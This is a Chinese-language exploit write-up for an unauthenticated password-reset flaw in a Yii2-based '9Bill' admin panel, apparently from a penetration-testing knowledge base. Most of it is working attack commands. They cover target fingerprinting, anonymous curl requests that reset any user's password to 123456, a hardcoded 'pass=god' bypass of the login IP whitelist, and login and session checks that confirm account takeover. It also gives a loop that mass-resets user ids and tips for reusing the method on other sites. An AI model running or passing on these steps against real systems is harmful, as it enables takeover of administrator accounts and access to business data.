# 9Bill（Yii2）后台 /User/index/reset-password 零鉴权 → 任意账号口令重置为默认值 123456

## 0. 适用面与指纹

- Yii2 应用，路由前缀 `/index/<action>`，用户模块 `/User/index/<action>`；后台登录页 `/index/login`，后台主框架 `/index/main-index`。
- 页面特征：`<title>登陆</title>`、`<h1 class="logo-name">9Bill</h1>`、表单 `action="/index/login"`、字段 `LoginForm[username]` / `LoginForm[password]`、带 `csrf-param` / `_csrf`。
- 对外伪装：**不带 pass 会话**时 `/index/login`、`/index/index` 一律 `302 → https://www.baidu.com/`（0B）。第一眼像"站点下线"，不要据此判死。
- 同族已知面（可组合使用，别重复造）：
  - `/index/ps?pass=god` 硬编码口令写 `session['pass']=1` 绕过 LOGIN_IP 白名单（见 kb `9bill-index-ps-pass-god-hardcoded-session-login-ip-whitelist`）；
  - `/api/getwebcode` 硬编码盐 + 可控 URL 全回显，可 `file://` 任意读源码（见 kb `yii2-api-getwebcode-hardcoded-salt-ssrf-lfi`）；
  - 生产 YII_DEBUG 误开，5xx 回显绝对路径与完整栈（见 kb `yii2-yii-debug-on-error-page-path-stack-disclosure`）。

## 1. 前置条件

- 目标可达；`curl -k --http1.1` 直连稳定。走 mitm 代理或强制 HTTP/2 易 TLS EOF / 响应被改写（典型假阴性）。
- **重置接口本身零前提**：不需要账号、Cookie、Referer、CSRF、验证码。
- 只需知道/枚举出一个**存在的用户 id**。
- 若要进一步验证"口令确实被改写并取得会话"，需要能打开登录页 → 依赖 `GET /index/ps?pass=god` 写 pass 会话，否则登录页 302→baidu。

## 2. 源码根因

`modules/User/controllers/IndexController.php`：

- `behaviors()` 只注册了 `VerbFilter`，`actions` 数组整段被注释 → **无 AccessControl**；未重写 `beforeAction`；父类 `app\base\BaseController` 无 `beforeAction` / `AccessControl` / `isGuest` 判定（全文只有业务常量与工具方法）。

```php
// 约 271–289 行
public function actionResetPassword()
{
    $id = \Yii::$app->request->get('id');
    $model = $this->findUserModel($id);
    $model->password = User::createHashPasswd(DEFAULT_PASSWORD);   // DEFAULT_PASSWORD = 123456
    $model->pw_status = "0";
    if($model->save()){
        \Yii::$app->getSession()->setFlash('success','重置密码成功！新密码：'.DEFAULT_PASSWORD);
    }
    // ...
    return $this->redirect(['index/index']);
}

// 约 296–305 行
protected function findUserModel($id)
{
    $model = User::find()->where('id = :id', [' :id' => $id])->one();  // 取不到 → NotFoundHttpException
    ...
}
```

⇒ 匿名请求直接穿越到"改密 → save → 302 回用户列表"，链条里没有任何身份维度。

## 3. 复现（五步，含真假分叉）

```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C="curl -sS -k --http1.1 --noproxy '*' -A $UA"
```

### ① 核心一击：匿名重置（无任何 Cookie）

```bash
$C -D rp.h -o rp.out "$T/User/index/reset-password?id=<用户id>"
```

期望：

```
HTTP/1.1 302 Found
Location: https://<target>/User/index/index
Content-Length: 0
Set-Cookie: PHPSESSID=<PHPSESSID>; path=/; HttpOnly
```

302 来自 `actionResetPassword` 末尾的 `$this->redirect(['index/index'])`，说明 `$model->save()` 分支已被执行。

### ② 阴性对照：不存在的用户

```bash
$C -o neg.out -w '%{http_code}\n' "$T/User/index/reset-password?id=999999"
```

期望：`500` + 9B 正文 `Not found`（`findUserModel` 抛 404 后 quiet 处理）。

> 口径提醒：本轮另对 `id=100..160` 逐号探测，出现 `500 / 66990B`（Database Exception）响应；**只有 `9B "Not found"` 才是"用户不存在"**，长正文 500 属存在性不明，不要当作阴性。

### ③ 拿登录页与 `_csrf`（绕过 LOGIN_IP 白名单）

```bash
$C -c cj.txt -o /dev/null "$T/index/ps?pass=god"        # 期望 200 / 正文恰好 "OK"
$C -b cj.txt -c cj.txt -o login.html "$T/index/login"   # 期望 200 / ~4436B 登录表单
CSRF=$(grep -oP 'name="_csrf" value="\K[^"]+' login.html)
```

### ④ 用默认口令登录（真/假分叉）

```bash
# 真：重置后的口令
$C -b cj.txt -c cj.txt -o ok.out -w '%{http_code} %{size_download}\n' \
   --data-urlencode "_csrf=$CSRF" \
   --data-urlencode 'LoginForm[username]=<用户名>' \
   --data-urlencode 'LoginForm[password]=123456' \
   "$T/index/login"
# 期望 500 / ~62639B，Yii2 调试页栈顶：
#   #1 LoginForm.php(70): app\modules\User\models\Root->getRoot(20)
#   #2 IndexController.php(1809): app\models\LoginForm->login()
#   Trying to get property of non-object in modules/User/models/Root.php:51

# 假：错误口令（阴性对照）
$C -b cj.txt -c cj.txt -o bad.out -w '%{http_code} %{size_download}\n' \
   --data-urlencode "_csrf=$CSRF" \
   --data-urlencode 'LoginForm[username]=<用户名>' \
   --data-urlencode 'LoginForm[password]=WrongPassword123' \
   "$T/index/login"
# 期望 200 / ~4513B，正文 <div class="help-block help-block-error">用户名或密码不正确！</div>
```

关键机制：**登录返回 500 不等于失败**。`LoginForm::login()` 先写 session（`user_id` / `realname` / `username` / `email` / `root_id`），之后才调 `RootModel->getRoot()`；若该 `root_id` 在 `op_root` 中不存在就会 500，但 session 已落盘。

### ⑤ 控制权判据（必须做）

```bash
$C -b cj.txt -o pers.out -w '%{http_code} %{size_download}\n' "$T/index/personal"
# 期望 200 / ~6808B，正文含该账号用户名与后台 realname（来自服务端 session，不是回显参数）

$C -b cj.txt -o ui.out -w '%{http_code} %{size_download}\n' "$T/User/index/index"
# 期望 500 / ~66915B，正文 SQLSTATE[42S02] ... Table '<db>.op_business' doesn't exist
# 说明已越过登录闸门进入模块控制器业务代码（表缺失属另一回事，不代表没权限）
```

### 批量（会真实改密，仅在授权范围内小范围使用）

```bash
for id in $(seq 100 160); do
  printf '%s ' "$id"; $C -o /dev/null -w '%{http_code}\n' "$T/User/index/reset-password?id=$id"; sleep 2
done
# 302=已重置；500+9B "Not found"=不存在；500+长正文=存在性不明
```

## 4. 判据表（缺一不可）

| 观察 | 结论 |
|---|---|
| `?id=<存在的id>` → 302 + Location `/User/index/index` + 0B | 改密分支已执行（核心成立） |
| `?id=999999` → 500 + 9B `Not found` | 阴性对照成立，接口不是"恒定 302" |
| `/index/login` 无 pass 会话 → 302→baidu；有 pass 会话 → 200 登录表单 | 登录页可正常访问（排除 WAF 统一伪造层） |
| 登录 `123456` → 500 + `LoginForm->login()` 栈；错口令 → 200 + "用户名或密码不正确！" | 口令**确已被改写**（排除"不校验密码"与"页面恒定回显"） |
| 同 Cookie jar `GET /index/personal` → 200 且回显本人用户名/realname | 会话确实签发，账号接管成立 |

## 5. 失败 / 假阴性常见原因

1. **走了代理或 HTTP/2** → 先退回 `curl -k --http1.1 --noproxy '*'` 复测再下结论。
2. 没带 pass 会话就看登录页 → 302→baidu，误判"站点不可用"；先打 `/index/ps?pass=god`。
3. 把 `500 + 9B "Not found"` 当成利用成功 → 那是**用户不存在**，不是重置成功。
4. 把登录 500 当失败 → 先看栈里有没有 `LoginForm->login()`，再查 `/index/personal`。
5. 把 `200 + "用户名或密码不正确！"` 当成口令正确 → 那是阴性对照的形态。
6. 已存在 id 也可能回 500 + 长正文（Database Exception）；只有 9B `Not found` 可判"不存在"。
7. 重置是幂等的：同一 id 再打一次仍 302，但每次都会把口令重置回 123456（可用于"改密被他人改回"的复活）。
8. 别只打首页判活：本应用的匿名 302→baidu 是刻意的伪装。

## 6. 影响与边界（如实）

- **已证**：匿名一条无参数 GET 即可把任意已存在用户（含管理员）口令重置为全局默认值 `123456`，并成功登录取得后台会话（`/index/personal` 200 回显本人身份）。
- **未证**：未读取商户/订单/风控等业务数据（模块表缺失，业务页 500），未做写操作。
- **定级 critical**：缺失鉴权直接导致任意账号接管，零前置凭据；且接口自身就是用户 id 存在性 oracle，可批量扫。
- **换站复用判据**：Yii2 里优先 grep 全站 `function action.*(Password|Passwd|Reset)`，再看对应 Controller 的 `behaviors()` 是否只挂 `VerbFilter`、父类有无 `beforeAction` / `AccessControl`；发现 `DEFAULT_PASSWORD` 常量的站点，重点看所有引用它的 action。